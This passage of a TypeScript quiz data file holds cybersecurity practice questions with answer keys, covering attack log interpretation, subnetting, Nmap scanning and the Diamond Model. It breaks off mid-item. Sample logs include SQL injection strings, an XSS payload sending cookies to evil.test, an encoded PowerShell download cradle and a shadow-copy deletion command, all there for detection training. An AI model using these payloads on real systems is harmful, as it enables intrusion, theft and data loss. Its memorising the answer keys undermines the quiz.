import type { AnyQuestion } from "../lib/types";

export const PRACTICAL_BANK: readonly AnyQuestion[] = [
  // =========================================================================
  // 1. CONSOLE ATTACK INTERPRETATION (12 items)
  // =========================================================================
  {
    id: "prac-console-1",
    kind: "console_mcq",
    sourceType: "practical",
    category: "CONSOLE ATTACK INTERPRETATION",
    prompt: "Examine the web server access log below. What type of attack is source IP 203.0.113.42 attempting?",
    console: {
      title: "/var/log/apache2/access.log",
      shell: "log",
      lines: [
        '10.10.2.15 - - [14/Dec/2026:09:11:02 +0800] "GET /index.html HTTP/1.1" 200 4120',
        '203.0.113.42 - - [14/Dec/2026:09:12:18 +0800] "GET /products.php?id=1 HTTP/1.1" 200 1894',
        '203.0.113.42 - - [14/Dec/2026:09:12:24 +0800] "GET /products.php?id=1%27%20OR%201%3D1-- HTTP/1.1" 500 532',
        '203.0.113.42 - - [14/Dec/2026:09:12:31 +0800] "GET /products.php?id=1%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1" 200 9412',
      ],
      highlightLines: [3, 4],
    },
    options: [
      "SQL Injection (SQLi)",
      "Cross-Site Scripting (XSS)",
      "ARP Cache Poisoning",
      "DNS Tunneling",
    ],
    correctOptionIndex: 0,
    explanation:
      "URL-decoded payloads `' OR 1=1--` and `UNION SELECT username,password FROM users--` in the `id` query parameter are classic SQL Injection signatures, returning HTTP 200 with 9,412 bytes on the UNION query.",
  },
  {
    id: "prac-console-2",
    kind: "console_mcq",
    sourceType: "practical",
    category: "CONSOLE ATTACK INTERPRETATION",
    prompt: "Review the Nginx request log screenshot. Which attack is demonstrated in the highlighted request?",
    console: {
      title: "/var/log/nginx/access.log",
      shell: "log",
      lines: [
        '172.16.8.20 - - [14/Dec/2026:10:04:11 +0800] "GET /search?q=laptop HTTP/1.1" 200 2210',
        '198.51.100.77 - - [14/Dec/2026:10:04:49 +0800] "GET /search?q=<script>fetch(\'https://evil.test/steal?c=\'+document.cookie)</script> HTTP/1.1" 200 2318',
        '172.16.8.20 - - [14/Dec/2026:10:05:02 +0800] "GET /assets/app.js HTTP/1.1" 200 14200',
      ],
      highlightLines: [2],
    },
    options: [
      "Reflected Cross-Site Scripting (XSS)",
      "Directory Traversal",
      "SYN Flood (DoS)",
      "SQL Injection",
    ],
    correctOptionIndex: 0,
    explanation:
      "The attacker embeds a `<script>` tag inside the `q=` URL parameter to read `document.cookie` and exfiltrate it to an external server, which is Reflected XSS.",
  },
  {
    id: "prac-console-3",
    kind: "console_mcq",
    sourceType: "practical",
    category: "CONSOLE ATTACK INTERPRETATION",
    prompt: "Analyze this `/var/log/auth.log` excerpt from a Linux server. What happened at 03:14:22?",
    console: {
      title: "/var/log/auth.log",
      shell: "linux",
      lines: [
        "Dec 14 03:14:15 srv-prod sshd[9102]: Failed password for invalid user admin from 45.155.205.91 port 51204 ssh2",
        "Dec 14 03:14:17 srv-prod sshd[9104]: Failed password for root from 45.155.205.91 port 51209 ssh2",
        "Dec 14 03:14:19 srv-prod sshd[9106]: Failed password for root from 45.155.205.91 port 51215 ssh2",
        "Dec 14 03:14:20 srv-prod sshd[9108]: Failed password for deploy from 45.155.205.91 port 51221 ssh2",
        "Dec 14 03:14:22 srv-prod sshd[9110]: Accepted password for deploy from 45.155.205.91 port 51228 ssh2",
      ],
      highlightLines: [5],
    },
    options: [
      "A successful SSH brute-force / dictionary compromise of the `deploy` account",
      "A harmless local cron job restarting sshd",
      "A DNS zone transfer from 45.155.205.91",
      "A False Positive because all login attempts were blocked",
    ],
    correctOptionIndex: 0,
    explanation:
      "Rapid repeated `Failed password` entries from `45.155.205.91` across multiple usernames followed by `Accepted password for deploy` confirms a successful SSH brute-force login.",
  },
  {
    id: "prac-console-4",
    kind: "console_mcq",
    sourceType: "practical",
    category: "CONSOLE ATTACK INTERPRETATION",
    prompt: "A user reports intermittent HTTPS certificate warnings and slow traffic. You run `arp -a`. What attack does this output indicate?",
    console: {
      title: "Workstation Terminal — arp -a",
      shell: "windows",
      lines: [
        "C:\\Users\\admin> arp -a",
        "Interface: 192.168.10.25 --- 0x6",
        "  Internet Address      Physical Address      Type",
        "  192.168.10.1          00-0c-29-8a-44-19     dynamic",
        "  192.168.10.14         00-50-56-c0-00-08     dynamic",
        "  192.168.10.88         00-0c-29-8a-44-19     dynamic",
      ],
      highlightLines: [4, 6],
    },
    options: [
      "ARP Spoofing / Man-in-the-Middle (MitM) attack",
      "Ransomware file encryption",
      "Ping of Death",
      "VLAN Trunking Misconfiguration",
    ],
    correctOptionIndex: 0,
    explanation:
      "Both the default gateway (`192.168.10.1`) and host `192.168.10.88` map to the exact same MAC address (`00-0c-29-8a-44-19`), a classic indicator of ARP spoofing for MitM interception.",
  },
  {
    id: "prac-console-5",
    kind: "console_mcq",
    sourceType: "practical",
    category: "CONSOLE ATTACK INTERPRETATION",
    prompt: "You inspect active network sockets on a Linux web server with `ss -tunap`. Which line indicates a likely C2 reverse shell?",
    console: {
      title: "root@web01:~# ss -tunap",
      shell: "linux",
      lines: [
        "Netid State   Recv-Q Send-Q Local Address:Port    Peer Address:Port   Process",
        'tcp   LISTEN  0      128    0.0.0.0:22            0.0.0.0:*           users:(("sshd",pid=812,fd=3))',
        'tcp   LISTEN  0      511    0.0.0.0:443           0.0.0.0:*           users:(("nginx",pid=944,fd=6))',
        'tcp   ESTAB   0      0      10.20.1.15:49812      185.220.101.4:4444  users:(("python3",pid=4419,fd=3))',
        'tcp   ESTAB   0      0      10.20.1.15:443        10.20.5.90:52114    users:(("nginx",pid=945,fd=12))',
      ],
      highlightLines: [4],
    },
    options: [
      "Outbound `python3` connection to `185.220.101.4:4444` (reverse shell / C2)",
      "`sshd` listening on `0.0.0.0:22`",
      "`nginx` serving a client on port 443",
      "Standard DNS resolution over UDP port 53",
    ],
    correctOptionIndex: 0,
    explanation:
      "An outbound `ESTAB` TCP session from a `python3` process to an external IP on port `4444` (the classic Metasploit/netcat handler port) strongly indicates a reverse shell to a C2 server.",
  },
  {
    id: "prac-console-6",
    kind: "console_mcq",
    sourceType: "practical",
    category: "CONSOLE ATTACK INTERPRETATION",
    prompt: "Look at the `tcpdump` packet capture on the external interface. What attack is occurring?",
    console: {
      title: "tcpdump -nn -i eth0 'tcp and port 443'",
      shell: "network",
      lines: [
        "14:22:01.000102 IP 198.18.0.12.41001 > 10.0.0.50.443: Flags [S], seq 1001, win 64240, length 0",
        "14:22:01.000118 IP 198.18.0.88.41002 > 10.0.0.50.443: Flags [S], seq 1002, win 64240, length 0",
        "14:22:01.000131 IP 198.18.0.214.41003 > 10.0.0.50.443: Flags [S], seq 1003, win 64240, length 0",
        "14:22:01.000145 IP 198.18.0.49.41004 > 10.0.0.50.443: Flags [S], seq 1004, win 64240, length 0",
        "14:22:01.000159 IP 198.18.0.193.41005 > 10.0.0.50.443: Flags [S], seq 1005, win 64240, length 0",
      ],
      highlightLines: [1, 2, 3, 4, 5],
    },
    options: [
      "TCP SYN Flood (Denial of Service)",
      "ARP Cache Poisoning",
      "SQL Injection",
      "Man-in-the-Middle SSL Stripping",
    ],
    correctOptionIndex: 0,
    explanation:
      "Thousands of packets per second with only `Flags [S]` (SYN) from spoofed/varying source IPs targeting port 443 without completing the 3-way handshake is a TCP SYN Flood DoS attack.",
  },
  {
    id: "prac-console-7",
    kind: "console_mcq",
    sourceType: "practical",
    category: "CONSOLE ATTACK INTERPRETATION",
    prompt: "An EDR alert shows this command-line execution from Windows Event ID 4688. Why is it flagged as malicious?",
    console: {
      title: "Windows Security Log — Process Creation (Event 4688)",
      shell: "windows",
      lines: [
        "Account Name:        CORP\\m.santos",
        "Creator Process:     C:\\Program Files\\Microsoft Office\\WINWORD.EXE",
        "New Process Name:    C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "Command Line:        powershell.exe -NoP -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADkAOQAuADUALwBwAC4AcABzADEAJwApAA==",
      ],
      highlightLines: [2, 4],
    },
    options: [
      "WINWORD.EXE spawned a hidden, Base64-encoded PowerShell cradle to download and run a remote script",
      "WINWORD.EXE is updating Microsoft Office signatures normally",
      "The user ran `gpupdate /force` to refresh domain policies",
      "Windows Defender is running a scheduled offline scan",
    ],
    correctOptionIndex: 0,
    explanation:
      "Office (`WINWORD.EXE`) spawning `powershell.exe` with `-W Hidden` and `-Enc` (Base64-encoded `IEX (New-Object Net.WebClient).DownloadString(...)`) is a classic malicious macro / phishing execution pattern.",
  },
  {
    id: "prac-console-8",
    kind: "console_mcq",
    sourceType: "practical",
    category: "CONSOLE ATTACK INTERPRETATION",
    prompt: "Which vulnerability is being exploited in line 2 of this web application log?",
    console: {
      title: "/var/log/app/http.log",
      shell: "log",
      lines: [
        '10.5.4.11 - GET /download?file=report_q4.pdf HTTP/1.1 -> 200 OK',
        '192.0.2.88 - GET /download?file=../../../../etc/passwd HTTP/1.1 -> 200 OK',
        '192.0.2.88 - GET /download?file=../../../../etc/shadow HTTP/1.1 -> 403 Forbidden',
      ],
      highlightLines: [2],
    },
    options: [
      "Directory Traversal / Path Traversal",
      "Cross-Site Request Forgery (CSRF)",
      "Buffer Overflow",
      "DNS Spoofing",
    ],
    correctOptionIndex: 0,
    explanation:
      "Using `../` sequences to escape the intended web directory and read `/etc/passwd` (returning 200 OK) is a Directory / Path Traversal vulnerability.",
  },
  {
    id: "prac-console-9",
    kind: "console_mcq",
    sourceType: "practical",
    category: "CONSOLE ATTACK INTERPRETATION",
    prompt: "Users on Subnet B complain that `portal.corp.local` redirects to a fake login page. Compare the two `nslookup` outputs. What attack occurred?",
    console: {
      title: "DNS Diagnostic Comparison",
      shell: "windows",
      lines: [
        "# Expected (Internal DNS Server 10.10.1.10):",
        "Name:    portal.corp.local",
        "Address: 10.10.5.20",
        "",
        "# Observed on compromised subnet resolver (10.10.2.99):",
        "Name:    portal.corp.local",
        "Address: 45.33.99.210",
      ],
      highlightLines: [7],
    },
    options: [
      "DNS Spoofing / DNS Cache Poisoning",
      "SQL Injection",
      "Keylogger Installation",
      "Privilege Escalation via SUID",
    ],
    correctOptionIndex: 0,
    explanation:
      "The internal hostname `portal.corp.local` resolves to an unauthorized external IP (`45.33.99.210`) instead of `10.10.5.20`, indicating DNS Spoofing / Cache Poisoning.",
  },
  {
    id: "prac-console-10",
    kind: "fill_blank",
    sourceType: "practical",
    category: "CONSOLE ATTACK INTERPRETATION",
    prompt: "Inspect the log screenshot and fill in the attacker's source IP address and the HTTP status code indicating the SQL Injection query succeeded.",
    console: {
      title: "/var/log/apache2/access.log",
      shell: "log",
      lines: [
        '10.0.1.24 - - [14/Dec/2026:11:02:09 +0800] "GET /login HTTP/1.1" 200 1402',
        '198.51.100.64 - - [14/Dec/2026:11:03:41 +0800] "POST /api/login HTTP/1.1" 401 118',
        '198.51.100.64 - - [14/Dec/2026:11:03:55 +0800] "GET /users?id=1%20UNION%20SELECT%201,password%20FROM%20admins-- HTTP/1.1" 200 8740',
      ],
      highlightLines: [3],
    },
    template: "Attacker IP: {{0}} | Successful SQLi HTTP Status Code: {{1}}",
    blanks: [
      {
        label: "Attacker Source IP",
        placeholder: "e.g. 192.0.2.1",
        acceptedAnswers: ["198.51.100.64"],
      },
      {
        label: "HTTP Status Code",
        placeholder: "e.g. 200",
        acceptedAnswers: ["200"],
      },
    ],
    explanation:
      "Source IP `198.51.100.64` sent the `UNION SELECT` payload and received an HTTP `200` status code with an 8,740-byte response body.",
  },
  {
    id: "prac-console-11",
    kind: "console_mcq",
    sourceType: "practical",
    category: "CONSOLE ATTACK INTERPRETATION",
    prompt: "An endpoint monitor captures these events in 10 seconds on a file server. What malware behavior is shown?",
    console: {
      title: "EDR File & Process Telemetry",
      shell: "windows",
      lines: [
        "[14:01:02] PROC_EXEC: vssadmin.exe delete shadows /all /quiet",
        "[14:01:03] FILE_RENAME: \\\\filesrv\\Finance\\Q4_Budget.xlsx -> Q4_Budget.xlsx.locked",
        "[14:01:03] FILE_RENAME: \\\\filesrv\\Finance\\Payroll.csv -> Payroll.csv.locked",
        "[14:01:04] FILE_CREATE: \\\\filesrv\\Finance\\README_RESTORE_FILES.txt",
      ],
      highlightLines: [1, 2, 4],
    },
    options: [
      "Ransomware deleting Volume Shadow Copies and encrypting shared files",
      "Automated Windows Backup archiving older spreadsheets",
      "An accidental `mv` command run by a Linux administrator",
      "A harmless false positive from FileVault",
    ],
    correctOptionIndex: 0,
    explanation:
      "Deleting shadow copies (`vssadmin.exe delete shadows /all /quiet`) to prevent recovery, bulk-renaming files to `.locked`, and dropping a ransom note (`README_RESTORE_FILES.txt`) is unmistakable ransomware activity.",
  },
  {
    id: "prac-console-12",
    kind: "console_mcq",
    sourceType: "practical",
    category: "CONSOLE ATTACK INTERPRETATION",
    prompt: "During a Linux incident investigation, you run `find / -perm -4000 2>/dev/null`. Which entry is the most suspicious privilege escalation risk?",
    console: {
      title: "analyst@app01:~$ find / -perm -4000 -ls 2>/dev/null",
      shell: "linux",
      lines: [
        "131082  64 -rwsr-xr-x 1 root root  64152 Feb  2  2025 /usr/bin/passwd",
        "131099  48 -rwsr-xr-x 1 root root  44808 Feb  2  2025 /usr/bin/sudo",
        "524901  28 -rwsr-xr-x 1 root root  27104 Dec 14 02:18 /tmp/.cache/bash_root",
      ],
      highlightLines: [3],
    },
    options: [
      "A hidden SUID root binary located at `/tmp/.cache/bash_root`",
      "`/usr/bin/passwd` having the SUID bit set",
      "`/usr/bin/sudo` owned by `root`",
      "Redirecting errors with `2>/dev/null`",
    ],
    correctOptionIndex: 0,
    explanation:
      "`/usr/bin/passwd` and `/usr/bin/sudo` legitimately require SUID root, whereas a newly created SUID root shell at `/tmp/.cache/bash_root` is a classic local privilege escalation backdoor.",
  },

  // =========================================================================
  // 2. NETWORKING & SUBNETTING (10 items)
  // =========================================================================
  {
    id: "prac-net-1",
    kind: "fill_blank",
    sourceType: "practical",
    category: "NETWORKING & SUBNETTING",
    prompt: "Convert the CIDR prefix `/26` into its dotted-decimal subnet mask and calculate the number of usable host IP addresses.",
    template: "Subnet Mask: {{0}} | Usable Host Addresses: {{1}}",
    blanks: [
      {
        label: "Subnet Mask for /26",
        placeholder: "e.g. 255.255.255.x",
        acceptedAnswers: ["255.255.255.192"],
      },
      {
        label: "Usable Hosts",
        placeholder: "number",
        acceptedAnswers: ["62"],
      },
    ],
    explanation:
      "`/26` leaves `32 - 26 = 6` host bits. The 4th octet has 2 network bits (`128 + 64 = 192`), giving `255.255.255.192`. Usable hosts = `2^6 - 2 = 64 - 2 = 62`.",
  },
  {
    id: "prac-net-2",
    kind: "fill_blank",
    sourceType: "practical",
    category: "NETWORKING & SUBNETTING",
    prompt: "Given the host IP `192.168.10.75/26`, determine the Network Address and the Broadcast Address of its subnet.",
    template: "Network Address: {{0}} | Broadcast Address: {{1}}",
    blanks: [
      {
        label: "Network Address",
        placeholder: "192.168.10.x",
        acceptedAnswers: ["192.168.10.64"],
      },
      {
        label: "Broadcast Address",
        placeholder: "192.168.10.x",
        acceptedAnswers: ["192.168.10.127"],
      },
    ],
    explanation:
      "A `/26` subnet has a block size of `256 - 192 = 64` (subnets: `.0`, `.64`, `.128`, `.192`). `75` falls in the `.64` block, so Network = `192.168.10.64` and Broadcast = `192.168.10.127`.",
  },
  {
    id: "prac-net-3",
    kind: "fill_blank",
    sourceType: "practical",
    category: "NETWORKING & SUBNETTING",
    prompt: "Given `10.0.5.130/25`, find the First Usable Host IP and the Last Usable Host IP in this subnet.",
    template: "First Usable IP: {{0}} | Last Usable IP: {{1}}",
    blanks: [
      {
        label: "First Usable Host IP",
        placeholder: "10.0.5.x",
        acceptedAnswers: ["10.0.5.129"],
      },
      {
        label: "Last Usable Host IP",
        placeholder: "10.0.5.x",
        acceptedAnswers: ["10.0.5.254"],
      },
    ],
    explanation:
      "A `/25` (`255.255.255.128`) splits the `/24` into `.0–.127` and `.128–.255`. `130` is in `.128/25` (Network `.128`, Broadcast `.255`), so usable hosts are `10.0.5.129` through `10.0.5.254`.",
  },
  {
    id: "prac-net-4",
    kind: "fill_blank",
    sourceType: "practical",
    category: "NETWORKING & SUBNETTING",
    prompt: "A branch office uses `172.16.4.200/28`. Identify its Subnet Mask and Network Address.",
    template: "Subnet Mask: {{0}} | Network Address: {{1}}",
    blanks: [
      {
        label: "Subnet Mask for /28",
        placeholder: "255.255.255.x",
        acceptedAnswers: ["255.255.255.240"],
      },
      {
        label: "Network Address",
        placeholder: "172.16.4.x",
        acceptedAnswers: ["172.16.4.192"],
      },
    ],
    explanation:
      "`/28` uses 4 host bits (`256 - 16 = 240`, so `255.255.255.240`). Multiples of 16 near 200 are `192` and `208`, so `172.16.4.200` belongs to network `172.16.4.192` (usable `.193–.206`, broadcast `.207`).",
  },
  {
    id: "prac-net-5",
    kind: "fill_blank",
    sourceType: "practical",
    category: "NETWORKING & SUBNETTING",
    prompt: "You need a subnet that supports at least 25 usable host IPs while wasting as few addresses as possible. What CIDR prefix and usable host count does it provide?",
    template: "Smallest CIDR Prefix (include /): {{0}} | Total Usable Hosts: {{1}}",
    blanks: [
      {
        label: "CIDR Prefix",
        placeholder: "e.g. /27",
        acceptedAnswers: ["/27", "27"],
      },
      {
        label: "Usable Host Count",
        placeholder: "number",
        acceptedAnswers: ["30"],
      },
    ],
    explanation:
      "`/28` only gives `2^4 - 2 = 14` hosts (too small). `/27` gives `2^5 - 2 = 30` usable hosts, which fits 25 hosts with minimal waste.",
  },
  {
    id: "prac-net-6",
    kind: "console_mcq",
    sourceType: "practical",
    category: "NETWORKING & SUBNETTING",
    prompt: "A workstation has no internet or intranet access. Inspect its `ipconfig /all` output. What is the root cause?",
    console: {
      title: "Windows Command Prompt — ipconfig /all",
      shell: "windows",
      lines: [
        "Ethernet adapter Ethernet0:",
        "   Connection-specific DNS Suffix  . :",
        "   DHCP Enabled. . . . . . . . . . . : Yes",
        "   Autoconfiguration Enabled . . . . : Yes",
        "   Autoconfiguration IPv4 Address. . : 169.254.42.19(Preferred)",
        "   Subnet Mask . . . . . . . . . . . : 255.255.0.0",
        "   Default Gateway . . . . . . . . . :",
      ],
      highlightLines: [5, 7],
    },
    options: [
      "The client failed to reach a DHCP server and fell back to an APIPA address (`169.254.x.x`)",
      "The workstation was assigned a valid RFC 1918 Class B address",
      "The firewall blocked HTTPS port 443 only",
      "Group Policy disabled the network adapter",
    ],
    correctOptionIndex: 0,
    explanation:
      "`169.254.0.0/16` is APIPA (Automatic Private IP Addressing). Windows assigns it with an empty Default Gateway when DHCP is enabled but no DHCP server responds.",
  },
  {
    id: "prac-net-7",
    kind: "console_mcq",
    sourceType: "practical",
    category: "NETWORKING & SUBNETTING",
    prompt: "A Linux host can ping `192.168.20.10` on its local LAN, but cannot reach other subnets or the internet. Inspect `ip a` and `ip route`. What is misconfigured?",
    console: {
      title: "user@host:~$ ip -br addr && ip route",
      shell: "linux",
      lines: [
        "eth0             UP             192.168.20.45/24",
        "",
        "default via 192.168.10.1 dev eth0",
        "192.168.20.0/24 dev eth0 proto kernel scope link src 192.168.20.45",
      ],
      highlightLines: [1, 3],
    },
    options: [
      "The default gateway (`192.168.10.1`) is not inside the host's `192.168.20.0/24` subnet",
      "The `/24` subnet mask only allows 1 usable host",
      "The `eth0` interface is administratively down",
      "`192.168.20.45` is a public IP address",
    ],
    correctOptionIndex: 0,
    explanation:
      "A host's default gateway must reside in the same local subnet (`192.168.20.x`). Because `192.168.10.1` is outside `192.168.20.0/24`, off-subnet routing fails.",
  },
  {
    id: "prac-net-8",
    kind: "diagram_match",
    sourceType: "practical",
    category: "NETWORKING & SUBNETTING",
    prompt: "Complete the enterprise network segmentation diagram by matching each zone/component to its proper place.",
    diagramType: "network_topology",
    diagramData: {
      subtitle: "Enterprise Perimeter & Subnet Architecture",
      scenario: "Public users access the company website, while internal employees sit on a private segmented LAN.",
    },
    slots: [
      {
        id: "dmz",
        label: "DMZ (Screened Subnet)",
        hint: "Hosts externally reachable services",
        options: [
          "Public Web & Mail Servers",
          "Domain Controller & HR Database",
          "ISP Backbone Router",
          "Workstation DHCP Scope",
        ],
        correctOption: "Public Web & Mail Servers",
      },
      {
        id: "internal",
        label: "Internal Private LAN (10.10.0.0/16)",
        hint: "Protected behind inner firewall rules",
        options: [
          "Public Web & Mail Servers",
          "Domain Controller & HR Database",
          "Anonymous Internet Traffic",
          "External DNS Root Hints",
        ],
        correctOption: "Domain Controller & HR Database",
      },
      {
        id: "perimeter",
        label: "Perimeter Security Appliance",
        hint: "Enforces ACLs between Untrusted, DMZ, and Trusted zones",
        options: [
          "Layer 2 Unmanaged Switch",
          "Stateful Firewall",
          "DHCP Relay Agent",
          "Print Server",
        ],
        correctOption: "Stateful Firewall",
      },
    ],
    explanation:
      "Public-facing servers go in the DMZ; sensitive internal assets like Domain Controllers and HR DBs stay in the internal RFC 1918 LAN; a stateful firewall enforces zone policies between Internet, DMZ, and Internal LAN.",
  },
  {
    id: "prac-net-9",
    kind: "console_mcq",
    sourceType: "practical",
    category: "NETWORKING & SUBNETTING",
    prompt: "Which IP address in this routing/connection table is a PUBLIC (routable) IP rather than an RFC 1918 private address?",
    console: {
      title: "Firewall Connection Table",
      shell: "network",
      lines: [
        "1. 10.240.12.8:51422   -> 172.16.40.10:443",
        "2. 192.168.50.14:51430 -> 172.31.255.20:3306",
        "3. 10.240.12.9:51499   -> 172.32.10.5:443",
        "4. 172.20.5.100:51510  -> 192.168.1.1:53",
      ],
      highlightLines: [3],
    },
    options: [
      "172.32.10.5",
      "172.16.40.10",
      "172.31.255.20",
      "10.240.12.8",
    ],
    correctOptionIndex: 0,
    explanation:
      "RFC 1918 private ranges are `10.0.0.0/8`, `172.16.0.0/12` (`172.16.0.0` – `172.31.255.255`), and `192.168.0.0/16`. `172.32.10.5` is outside `172.16.0.0/12`, so it is a public IP!",
  },
  {
    id: "prac-net-10",
    kind: "fill_blank",
    sourceType: "practical",
    category: "NETWORKING & SUBNETTING",
    prompt: "Fill in the Windows commands to release the current DHCP lease and immediately request a fresh IP address.",
    console: {
      title: "Windows Command Prompt",
      shell: "windows",
      lines: [
        "C:\\> ipconfig /release",
        "C:\\> ipconfig /renew",
      ],
    },
    template: "Release lease: ipconfig {{0}} | Request new lease: ipconfig {{1}}",
    blanks: [
      {
        label: "Release Flag",
        placeholder: "/...",
        acceptedAnswers: ["/release"],
      },
      {
        label: "Renew Flag",
        placeholder: "/...",
        acceptedAnswers: ["/renew"],
      },
    ],
    explanation:
      "`ipconfig /release` drops the current DHCP IPv4 lease, and `ipconfig /renew` requests a new lease from the DHCP server.",
  },

  // =========================================================================
  // 3. ACTIVE & PASSIVE SCANNING (6 items)
  // =========================================================================
  {
    id: "prac-scan-1",
    kind: "diagram_match",
    sourceType: "practical",
    category: "RECONNAISSANCE & PENETRATION TESTING",
    prompt: "Classify each reconnaissance technique below as Active Scanning or Passive Reconnaissance.",
    diagramType: "active_passive",
    diagramData: {
      subtitle: "Active vs. Passive Reconnaissance Classification",
      scenario: "An authorized tester is mapping a target organization prior to vulnerability validation.",
    },
    slots: [
      {
        id: "t1",
        label: "nmap -sS -p 1-1000 203.0.113.10",
        hint: "Sends TCP SYN packets directly to the target host",
        options: ["Active Scanning", "Passive Reconnaissance"],
        correctOption: "Active Scanning",
      },
      {
        id: "t2",
        label: "Querying WHOIS & Certificate Transparency (crt.sh)",
        hint: "Uses third-party public registries without touching target",
        options: ["Active Scanning", "Passive Reconnaissance"],
        correctOption: "Passive Reconnaissance",
      },
      {
        id: "t3",
        label: "Running Nikto or Nessus directly against https://target.example",
        hint: "Sends HTTP probes and vulnerability payloads to target server",
        options: ["Active Scanning", "Passive Reconnaissance"],
        correctOption: "Active Scanning",
      },
      {
        id: "t4",
        label: "Checking Shodan, Google Dorks & LinkedIn job postings",
        hint: "Collects OSINT from cached search engines & public profiles",
        options: ["Active Scanning", "Passive Reconnaissance"],
        correctOption: "Passive Reconnaissance",
      },
    ],
    explanation:
      "Active scanning sends packets directly to the target (`nmap`, `Nikto`, `Nessus`), leaving log/IDS traces. Passive reconnaissance gathers public OSINT (`WHOIS`, `crt.sh`, `Shodan`, Google Dorks) without interacting with target systems.",
  },
  {
    id: "prac-scan-2",
    kind: "console_mcq",
    sourceType: "practical",
    category: "RECONNAISSANCE & PENETRATION TESTING",
    prompt: "Analyze the Nmap scan output below. Which statement accurately describes the target host?",
    console: {
      title: "root@kali:~# nmap -sV -p 21,22,80,3389 10.10.20.5",
      shell: "linux",
      lines: [
        "Nmap scan report for 10.10.20.5",
        "Host is up (0.0021s latency).",
        "PORT     STATE    SERVICE       VERSION",
        "21/tcp   closed   ftp",
        "22/tcp   open     ssh           OpenSSH 8.9p1 Ubuntu",
        "80/tcp   open     http          Apache httpd 2.4.52",
        "3389/tcp filtered ms-wbt-server",
      ],
      highlightLines: [4, 5, 6, 7],
    },
    options: [
      "SSH and HTTP are accepting connections, FTP is closed, and RDP (3389) is likely blocked by a firewall",
      "FTP is actively accepting anonymous logins",
      "RDP (3389) is open and ready for remote desktop login",
      "This was a passive OSINT scan that sent zero packets to 10.10.20.5",
    ],
    correctOptionIndex: 0,
    explanation:
      "`open` means a service is listening (22 SSH, 80 HTTP); `closed` means the host responded with RST (no service on 21); `filtered` means a firewall/filter dropped Nmap's probes on 3389.",
  },
  {
    id: "prac-scan-3",
    kind: "fill_blank",
    sourceType: "practical",
    category: "RECONNAISSANCE & PENETRATION TESTING",
    prompt: "Complete the Nmap command to perform an active TCP SYN stealth scan with service/version detection on target `10.10.1.50`.",
    template: "nmap {{0}} {{1}} 10.10.1.50",
    blanks: [
      {
        label: "TCP SYN Scan Flag",
        placeholder: "-s?",
        acceptedAnswers: ["-sS"],
        caseSensitive: true,
      },
      {
        label: "Service Version Flag",
        placeholder: "-s?",
        acceptedAnswers: ["-sV"],
        caseSensitive: true,
      },
    ],
    explanation:
      "`-sS` performs a TCP SYN (half-open) scan and `-sV` probes open ports to determine service/version banners.",
  },
  {
    id: "prac-scan-4",
    kind: "console_mcq",
    sourceType: "practical",
    category: "RECONNAISSANCE & PENETRATION TESTING",
    prompt: "Which type of active scan is demonstrated in the command below?",
    console: {
      title: "analyst@sec:~$ nmap -sn 192.168.50.0/24",
      shell: "linux",
      lines: [
        "Nmap scan report for 192.168.50.1",
        "Host is up (0.0011s latency).",
        "Nmap scan report for 192.168.50.14",
        "Host is up (0.0034s latency).",
        "Nmap done: 256 IP addresses (2 hosts up) scanned in 2.41 seconds",
      ],
    },
    options: [
      "Host discovery / Ping sweep (identifies live hosts without scanning ports)",
      "Full 65,535-port vulnerability exploit scan",
      "Passive DNS sniffing",
      "UDP banner grabbing",
    ],
    correctOptionIndex: 0,
    explanation:
      "`nmap -sn` disables port scanning and performs host discovery (ping/ARP sweep) to see which IPs on `192.168.50.0/24` are alive.",
  },
  {
    id: "prac-scan-5",
    kind: "console_mcq",
    sourceType: "practical",
    category: "RECONNAISSANCE & PENETRATION TESTING",
    prompt: "Why does an attacker perform passive scanning/OSINT (e.g., Shodan, DNS records, public GitHub repos) BEFORE active scanning?",
    console: {
      title: "Passive Recon Output — crt.sh & whois",
      shell: "network",
      lines: [
        "crt.sh results for %.acme-bank.example:",
        "  vpn.acme-bank.example",
        "  staging-api.acme-bank.example",
        "  jenkins-ci.acme-bank.example",
      ],
    },
    options: [
      "To map external assets and exposed subdomains without triggering the target's IDS/firewall logs",
      "Because passive scanning automatically patches vulnerabilities on the target",
      "Because active scanning cannot detect TCP port numbers",
      "To guarantee full root access on the target DNS server",
    ],
    correctOptionIndex: 0,
    explanation:
      "Passive reconnaissance reveals subdomains, IP ranges, and tech stacks from third-party sources without sending a single packet to the target, avoiding detection.",
  },
  {
    id: "prac-scan-6",
    kind: "fill_blank",
    sourceType: "practical",
    category: "RECONNAISSANCE & PENETRATION TESTING",
    prompt: "When Nmap sends probes to a port and receives no response (or an ICMP unreachable) because a firewall blocks the probes, Nmap reports the port state as what word?",
    template: "Port State: {{0}}",
    blanks: [
      {
        label: "Nmap Port State",
        placeholder: "open / closed / filtered",
        acceptedAnswers: ["filtered"],
      },
    ],
    explanation:
      "Nmap marks a port `filtered` when packet filtering (like a firewall) prevents Nmap from determining whether the port is open or closed.",
  },

  // =========================================================================
  // 4. DIAMOND MODEL OF INTRUSION ANALYSIS (6 items)
  // =========================================================================
  {
    id: "prac-diamond-1",
    kind: "diagram_match",
    sourceType: "practical",
    category: "DIAMOND MODEL OF INTRUSION ANALYSIS",
    prompt: "Map the 4 core vertices of the Diamond Model for this incident: 'APT-Midnight sent macro-laced phishing emails using Cobalt Strike beacons hosted on cdn-updates[.]net to compromise Acme Corp's Finance workstations.'",
    diagramType: "diamond_model",
    diagramData: {
      subtitle: "Incident: Phishing + Cobalt Strike Intrusion",
      scenario: "APT-Midnight -> Macro Phish + Cobalt Strike -> cdn-updates[.]net -> Acme Finance",
    },
    slots: [
      {
        id: "adversary",
        label: "Adversary",
        options: [
          "APT-Midnight",
          "Macro Phishing + Cobalt Strike",
          "cdn-updates[.]net",
          "Acme Corp Finance Workstations",
        ],
        correctOption: "APT-Midnight",
      },
      {
        id: "capability",
        label: "Capability",
        options: [
          "APT-Midnight",
          "Macro Phishing + Cobalt Strike",
          "cdn-updates[.]net",
          "Acme Corp Finance Workstations",
        ],
        correctOption: "Macro Phishing + Cobalt Strike",
      },
      {
        id: "infrastructure",
        label: "Infrastructure",
        options: [
          "APT-Midnight",
          "Macro Phishing + Cobalt Strike",
